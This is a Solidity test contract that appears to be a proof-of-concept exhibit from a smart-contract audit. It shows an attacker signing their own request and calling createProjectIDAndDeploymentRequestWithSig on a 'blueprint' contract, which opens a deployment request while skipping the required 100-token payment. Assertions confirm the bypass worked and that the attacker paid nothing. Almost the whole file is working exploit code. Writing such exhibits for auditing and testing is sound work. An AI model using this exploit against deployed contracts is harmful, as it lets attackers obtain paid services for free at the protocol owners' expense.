// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_298_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = vm.addr(0xB0B);
        _attacker(attacker);

        // Normal protocol setup: agent creation costs 100 mockToken
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        bytes32 pid = keccak256("freeProject1");
        string memory prop = "proposal1";
        string memory url = "https://example.com";

        bytes memory sig = _sign(pid, prop, url, 0xB0B);
        bytes memory data = abi.encodeWithSignature(
            "createProjectIDAndDeploymentRequestWithSig(bytes32,string,string,bytes)",
            pid, prop, url, sig
        );

        bool ok = _bypass("freeDeploymentRequest", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request");
        assertEq(mockToken.balanceOf(attacker), 0, "attacker paid");
    }

    function _sign(bytes32 pid, string memory prop, string memory url, uint256 pk)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
